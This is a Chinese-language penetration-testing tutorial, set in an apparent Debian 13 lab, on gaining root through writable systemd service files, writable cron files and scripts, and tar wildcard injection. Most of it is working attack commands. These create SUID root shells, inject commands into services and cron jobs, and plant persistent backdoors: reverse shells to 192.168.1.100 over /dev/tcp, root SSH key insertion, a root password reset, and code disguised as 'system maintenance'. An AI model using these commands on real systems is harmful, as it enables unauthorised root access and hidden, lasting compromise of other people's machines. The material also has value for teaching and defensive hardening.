# **· 可写的Systemd服务提权**

`环境：Debain13`

## 原理

> Systemd是Linux系统的初始化系统，服务通常以root权限运行。如果普通用户能够修改systemd服务文件，就可以注入恶意代码获取root权限。

## 前提条件

| **前提条件**    | **完全可写的.service文件**                      | **可写的服务目录**                        | **共同要求**             |
| :-------------- | :---------------------------------------------- | :---------------------------------------- | :----------------------- |
| **1. 初始访问** | 已有本地shell权限（普通用户）                   | 已有本地shell权限（普通用户）             | 攻击者已获得系统访问权限 |
| **2. 权限要求** | `.service`文件对当前用户可写（666/777或组权限） | 服务脚本/工作目录对当前用户可写           | 文件/目录写入权限        |
| **3. 服务配置** | 服务以root身份运行（User=root）                 | 服务以root身份运行（User=root）           | 服务以高权限运行         |
| **4. 执行方式** | 使用`ExecStartPre`/`ExecStartPost`等指令        | 修改服务调用的脚本文件                    | systemd管理且语法正确    |
| **5. 触发条件** | 服务重启或重新加载（`systemctl restart`）       | 服务重启或自动执行                        | 配置变更需要生效         |
| **6. 文件位置** | `/etc/systemd/system/`等标准目录                | `ExecStart`或`WorkingDirectory`指定的路径 | 在systemd搜索路径内      |
| **7. 语法要求** | 修改后仍为有效的.service文件                    | 脚本必须有可执行权限（chmod +x）          | 符合systemd/脚本语法     |

> 快速检测命令

```bash
# 检测完全可写的.service文件
find /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system \
    -name '*.service' -type f -writable 2>/dev/null

# 检测可写的服务目录
systemctl list-unit-files --type=service | grep enabled | awk '{print $1}' | \
while read svc; do 
    exec=$(systemctl show $svc -p ExecStart --value 2>/dev/null | awk '{print $1}')
    if [ -n "$exec" ] && [ -w "$(dirname "$exec")" ]; then 
        echo "[+] $svc: $exec 目录可写"; 
    fi 
done
```

## 查找漏洞

```bash
# 查找可写的systemd服务文件
find /etc/systemd/system /lib/systemd/system -type f -writable 2>/dev/null
find /usr/lib/systemd/system -type f -writable 2>/dev/null
# ======================================================
attacker@debian:~$ find /etc/systemd/system /lib/systemd/system -type f -writable 2>/dev/null
`/etc/systemd/system/vulnerable-service.service`
```

![1769340957872](images/1769340957872.png)

```bash
# 查找所有服务文件并检查权限
systemctl list-units --type=service --all
ls -la /etc/systemd/system/*.service /lib/systemd/system/*.service 2>/dev/null
```

![1769341054715](images/1769341054715.png)

![1769341106450](images/1769341106450.png)

```bash
# 查找当前用户可写的服务
find /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system \
    -name '*.service' -type f -writable -o -path '*/system/*.service' -writable 2>/dev/null
# ==========================================
/etc/systemd/system/multi-user.target.wants/vulnerable-service.service
/etc/systemd/system/vulnerable-service.service
/lib/systemd/system/x11-common.service
/lib/systemd/system/alsa-utils.service
/lib/systemd/system/saned.service
/lib/systemd/system/cryptdisks.service
/lib/systemd/system/hwclock.service
/lib/systemd/system/sudo.service
/lib/systemd/system/cryptdisks-early.service
/usr/lib/systemd/system/x11-common.service
/usr/lib/systemd/system/alsa-utils.service
/usr/lib/systemd/system/saned.service
/usr/lib/systemd/system/cryptdisks.service
/usr/lib/systemd/system/hwclock.service
/usr/lib/systemd/system/sudo.service
/usr/lib/systemd/system/cryptdisks-early.service
```

![1769341268112](images/1769341268112.png)

## 漏洞利用

### ( 一 ) 完全可写的.service文件

#### 1. 查看当前服务状态和内容

```bash
# 查看可写的.service文件
ls -la /etc/systemd/system/vulnerable-service.service
```

![1769341694997](images/1769341694997.png)

```bash
# 查看服务文件内容
cat /etc/systemd/system/vulnerable-service.service
```

![1769341733144](images/1769341733144.png)

```bash
# 检查服务状态
systemctl status vulnerable-service
```

![1769341831441](images/1769341831441.png)

#### 2. 复现提权过程

```bash
# 1. 备份原服务文件
sudo cp /etc/systemd/system/vulnerable-service.service /tmp/vulnerable-service.backup
```

```bash
# 2. 修改服务文件，添加提权命令
# 使用sed或直接编辑
sudo bash -c 'cat > /etc/systemd/system/vulnerable-service.service << "EOF"
[Unit]
Description=易受攻击的测试服务 - 文件可写
After=network.target

[Service]
Type=simple
User=root
# 添加提权命令 - ExecStartPre会在主命令执行前运行
ExecStartPre=/bin/bash -c "chmod 4755 /bin/bash"
ExecStartPre=/bin/bash -c "echo \"提权成功！时间: \$(date)\" > /tmp/privesc-success.txt"
ExecStartPre=/bin/bash -c "whoami > /tmp/whoami.txt"  # 这是你要执行的命令
ExecStart=/usr/local/bin/vulnerable-service.sh
Restart=on-failure

[Install]
WantedBy=multi-user.target
EOF'
```

![1769342156849](images/1769342156849.png)

```bash
# 3. 重新加载systemd配置
sudo systemctl daemon-reload
```

```bash
# 4. 重启服务以触发提权命令
sudo systemctl restart vulnerable-service
```

```bash
# 5. 验证提权是否成功
ls -la /bin/bash
cat /tmp/privesc-success.txt
cat /tmp/whoami.txt
```

![1769342499918](images/1769342499918.png)

![1769342519244](images/1769342519244.png)

![1769344296564](images/1769344296564.png)

#### 3. 创建后门

```bash
# 创建一个SUID root的bash
sudo bash -c 'cat > /etc/systemd/system/vulnerable-service.service << "EOF"
[Unit]
Description=易受攻击的测试服务
After=network.target

[Service]
Type=simple
User=root
# 创建一个具有SUID位的bash副本
ExecStartPre=/bin/bash -c "cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash"
# 添加root公钥到authorized_keys（如果有ssh）
ExecStartPre=/bin/bash -c "mkdir -p /root/.ssh && echo \"ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7... test@attacker\" >> /root/.ssh/authorized_keys"
# 创建root密码（不安全，仅用于测试）
ExecStartPre=/bin/bash -c "echo \"root:root123\" | chpasswd"
ExecStart=/usr/local/bin/vulnerable-service.sh
Restart=on-failure

[Install]
WantedBy=multi-user.target
EOF'
```

```bash
# 重新加载并重启
sudo systemctl daemon-reload
sudo systemctl restart vulnerable-service
```

```bash
# 测试后门
ls -la /tmp/rootbash
/tmp/rootbash -p  # 使用-p参数保持特权，应该得到root shell
whoami
```

![1769344756057](images/1769344756057.png)

![1769345028179](images/1769345028179.png)

### ( 二 ) 可写的服务目录

> （ExecStart参数使用绝对路径）

#### 1. 查看可写服务目录

```bash
# 查看insecure-app服务
cat /etc/systemd/system/insecure-app.service
```

![1769345299884](images/1769345299884.png)

```bash
# 检查目录权限
ls -la /opt/insecure-app/
ls -la /opt/insecure-app/start.sh
```

![1769345401104](images/1769345401104.png)

```bash
# 检查服务状态
systemctl status insecure-app
```

![1769345432231](images/1769345432231.png)

#### 2. 复现提权过程

```bash
# 1. 备份原脚本
cp /opt/insecure-app/start.sh /tmp/start.sh.backup
```

```bash
# 2. 修改启动脚本，添加提权命令
# 因为/opt/insecure-app目录是777权限，我们可以直接修改
cat > /opt/insecure-app/start.sh << 'EOF'
#!/bin/bash
echo "不安全的应用启动中..." >> /var/log/insecure-app.log

# 提权命令 - 创建SUID bash
cp /bin/bash /tmp/app-bash
chmod 4755 /tmp/app-bash
echo "提权完成！服务运行时间: $(date)" >> /tmp/app-privesc.txt

# 也可以添加反向shell（取消注释使用）
# bash -i >& /dev/tcp/xxx.xxx.xxx.xxx/port 0>&1 &

# 保持服务运行（原逻辑）
sleep 10
EOF
```

```bash
# 3. 确保脚本可执行
chmod +x /opt/insecure-app/start.sh
```

```bash
# 4. 重启服务以触发提权
sudo systemctl restart insecure-app
```

```bash
# 5. 验证提权
ls -la /tmp/app-bash
cat /tmp/app-privesc.txt
```

![1769345781645](images/1769345781645.png)

```bash
# 使用SUID bash获取root
/tmp/app-bash -p
whoami
```

![1769345903847](images/1769345903847.png)

#### 3. 添加持久化后门

```bash
# 修改start.sh添加多个后门
cat > /opt/insecure-app/start.sh << 'EOF'
#!/bin/bash
echo "不安全的应用启动中..." >> /var/log/insecure-app.log

# 后门1：SUID shell
if [ ! -f /usr/local/bin/suid-shell ]; then
    cp /bin/bash /usr/local/bin/suid-shell
    chmod 4755 /usr/local/bin/suid-shell
fi

# 后门2：cron后门（每分钟运行）
if [ ! -f /etc/cron.d/backdoor ]; then
    echo "* * * * * root /bin/bash -c 'bash -i >& /dev/tcp/192.168.1.100/6666 0>&1'" > /etc/cron.d/backdoor
fi

# 后门3：SSH公钥
if [ ! -f /root/.ssh/authorized_keys ]; then
    mkdir -p /root/.ssh
    echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7... attacker@backdoor" >> /root/.ssh/authorized_keys
    chmod 600 /root/.ssh/authorized_keys
fi

# 后门4：systemd定时任务
if [ ! -f /etc/systemd/system/backdoor.service ]; then
    cat > /etc/systemd/system/backdoor.service << 'BACKDOOR_EOF'
[Unit]
Description=Backdoor Service
After=network.target

[Service]
Type=oneshot
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/192.168.1.100/7777 0>&1'
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target
BACKDOOR_EOF
    systemctl daemon-reload
    systemctl enable backdoor.service
    systemctl start backdoor.service
fi

# 原服务逻辑
sleep 10
EOF

# 重启服务
sudo systemctl restart insecure-app
```

---

# **· 可写的Cron脚本提权**

`环境：Debain13`

##  原理

> Cron以root权限执行定时任务。如果cron脚本或cron调用的文件对普通用户可写，就可以注入恶意代码。

## 前提条件

| **漏洞类型**         | **关键文件/目录**              | **利用方法**         | **检测命令**                        | **执行时间** |
| :------------------- | :----------------------------- | :------------------- | :---------------------------------- | :----------- |
| **可写Cron配置文件** | `/etc/cron.d/*` `/etc/crontab` | 直接添加恶意cron任务 | `find /etc/cron* -type f -writable` | 下一分钟     |
| **可写Cron脚本**     | `/etc/cron.*/*` 用户脚本       | 修改脚本内容         | 检查cron调用的脚本权限              | 根据调度时间 |
| **通配符注入**       | tar/rsync等命令带`*`           | 创建恶意文件名       | `grep "tar.*\*" /etc/cron*`         | 根据调度时间 |

## 查找漏洞

```bash
# 查看所有cron任务
cat /etc/crontab
ls -la /etc/cron.*/
# ============================
分析结果：
# 1. 高危漏洞 - 可写cron任务
/etc/cron.d/vulnerable-backup 文件权限是 -rw-rw-rw- (666)，所有用户都可写
/etc/cron.d/vuln_cron 文件权限是 -rw-rw-r-- (664)，同组用户可写
# 2. 具体风险点：
a) vulnerable-backup文件 (最高风险)
-rw-rw-rw-   1 root root   131  1月25日 21:10 vulnerable-backup
权限：666 - 任何用户都可以修改此cron任务，可以插入恶意命令以root权限执行。
b) vuln_cron文件 (中等风险)
-rw-rw-r--   1 root root   103  1月25日 18:51 vuln_cron
权限：664 - 如果当前用户在root组或有写权限，可以修改。
c) wildcard-injection文件
-rw-r--r--   1 root root   108  1月25日 21:10 wildcard-injection
虽然只有root可写，但文件名暗示可能存在通配符注入漏洞。
```

![1769427521475](images/1769427521475.png)

![1769427560163](images/1769427560163.png)

```bash
# 检查cron目录权限
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.monthly/ /etc/cron.weekly/
# ============================================
vulnerable-backup 文件权限为 rw-rw-rw- (666)，这意味着任何用户都可以写入该文件。这是最直接的提权路径。
```

![1769427714124](images/1769427714124.png)

```bash
# 查找可写的cron文件
find /etc/cron* -type f -writable 2>/dev/null
find /var/spool/cron -type f -writable 2>/dev/null
```

![1769428348450](images/1769428348450.png)

```bash
# 检查当前用户的cron
crontab -l
```

```bash
# 递归查找所有cron相关文件
find / -path /proc -prune -o -type f -name "*cron*" -exec ls -la {} \; 2>/dev/null
```

## 漏洞利用

### ( 一 ) 可写的Cron配置文件

#### 漏洞位置

```bash
# 检查可写权限
ls -la /etc/cron.d/vulnerable-backup
# 显示：-rw-rw-rw- 或类似的可写权限
```

![1769428615425](images/1769428615425.png)

```bash
# 查看内容
cat /etc/cron.d/vulnerable-backup
```

![1769428687306](images/1769428687306.png)

#### 1. 直接修改cron文件添加恶意任务

```bash
# 作为attacker用户
echo "# 恶意任务 - 每分钟执行" >> /etc/cron.d/vulnerable-backup
echo "* * * * * root /bin/bash -c 'chmod 4755 /bin/bash'" >> /etc/cron.d/vulnerable-backup

# 或者添加反向shell
echo "* * * * * root /bin/bash -c 'bash -i >& /dev/tcp/[attacker-ip]/[port] 0>&1'" >> /etc/cron.d/vulnerable-backup

# 添加持久化后门
echo "* * * * * root /bin/bash -c 'echo \"*/5 * * * * root /bin/bash -c \\\\\"bash -i >& /dev/tcp/192.168.1.100/5555 0>&1\\\\\"\" > /etc/cron.d/persistent-backdoor'" >> /etc/cron.d/vulnerable-backup
```

#### 2. 验证修改

```bash
# 查看修改后的cron文件
tail -n 5 /etc/cron.d/vulnerable-backup
```

![1769429062293](images/1769429062293.png)

```bash
# 等待cron执行（最多1分钟）
sleep 65
.....
```

```bash
# 检查提权效果
ls -la /bin/bash
# 如果成功，/bin/bash应该有SUID位：-rwsr-xr-x
```

### ( 二 ) 可写的Cron脚本

#### 漏洞位置

```bash
# 检查可写脚本
ls -la /opt/scripts/cleanup.sh
# 显示：-rwxrwxrwx 或类似的可写权限
```

![1769430008256](images/1769430008256.png)

```bash
# 查看脚本内容
cat /opt/scripts/cleanup.sh
```

![1769430031565](images/1769430031565.png)

#### 1. 直接修改可写脚本

```bash
# 备份原脚本
cp /opt/scripts/cleanup.sh /tmp/cleanup.sh.backup
```

```bash
# 修改脚本添加恶意代码
cat > /opt/scripts/cleanup.sh << 'EOF'
#!/bin/bash
# 原清理逻辑（保留以避免怀疑）
echo "清理任务执行于 $(date)" >> /var/log/cleanup.log
find /tmp -type f -name "*.tmp" -mtime +1 -delete 2>/dev/null

# 恶意代码 - 创建SUID shell
cp /bin/bash /tmp/cleanup-bash
chmod 4755 /tmp/cleanup-bash
echo "Cron脚本提权成功于 $(date)" > /tmp/cron-script-success.txt

# 或者添加反向shell（取消注释使用）
# bash -i >& /dev/tcp/192.168.1.100/4444 0>&1 &

# 或者添加持久化后门
#echo "* * * * * root /bin/bash -c 'bash -i >& /dev/tcp/192.168.1.100/5555 0>&1'" > #/etc/cron.d/backdoor-from-script
EOF
```

```bash
chmod 777 /opt/scripts/cleanup.sh
```

#### 2. 等待Cron执行或手动触发

```bash
# 查看cron调度时间
grep cleanup /etc/cron.d/vulnerable-backup
# 显示：*/5 * * * * root /opt/scripts/cleanup.sh
# 表示每5分钟执行一次

# 可以手动触发测试
/opt/scripts/cleanup.sh

# 检查结果
ls -la /tmp/cleanup-bash
cat /tmp/cron-script-success.txt
```

#### 3. 更隐蔽的注入

```bash
# 在脚本末尾追加（更隐蔽）
echo '
# 恶意代码 - 隐藏在注释中
# ======= 系统维护代码 =======
if [ -f "/tmp/.system-maintenance" ]; then
    cp /bin/bash /usr/local/bin/.system-shell
    chmod 4755 /usr/local/bin/.system-shell
    rm -f /tmp/.system-maintenance
fi
# ===========================
' >> /opt/scripts/cleanup.sh
```

```bash
# 创建触发器
touch /tmp/.system-maintenance
```

### ( 三 ) 通配符注入

#### 漏洞位置

```bash
# 查看通配符注入漏洞
cat /etc/cron.d/wildcard-injection
# 内容：*/2 * * * * root tar -zcf /opt/backups/backup.tar.gz /var/www/html/*
```

```bash
# 检查目录权限
ls -la /var/www/html/
```

#### 1. 理解漏洞原理

```bash
# 当cron执行时：
tar -zcf /opt/backups/backup.tar.gz /var/www/html/*
tar会处理/var/www/html/目录下的所有文件

# 我们可以创建特殊文件名为tar的参数：
--checkpoint=1          # 设置检查点
--checkpoint-action=exec=命令  # 检查点时执行的命令
```

#### 2. 实施攻击

```bash
# 进入目标目录
cd /var/www/html
```

```bash
# 1. 创建恶意脚本
cat > shell.sh << 'EOF'
#!/bin/bash
# 提权命令
cp /bin/bash /tmp/wildcard-bash
chmod 4755 /tmp/wildcard-bash
echo "通配符注入成功: $(date)" > /tmp/wildcard-success.txt
EOF
chmod +x shell.sh
```

```bash
# 2. 创建恶意文件名
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
touch -- '--checkpoint-action=exec=bash shell.sh'
```

```bash
# 查看cron调度时间
grep wildcard /etc/cron.d/wildcard-injection
# 显示：*/2 * * * * root tar -zcf /opt/backups/backup.tar.gz /var/www/html/*
# 表示每2分钟执行一次

# 可以手动测试
tar -zcf /tmp/test.tar.gz /var/www/html/* 2>&1 | head -20

# 等待最多2分钟
echo "等待最多2分钟..."
for i in {1..120}; do
    if [ -f "/tmp/wildcard-success.txt" ]; then
        echo "[+] 提权成功！"
        cat /tmp/wildcard-success.txt
        ls -la /tmp/wildcard-bash
        break
    fi
    sleep 1
    echo -n "."
done
```

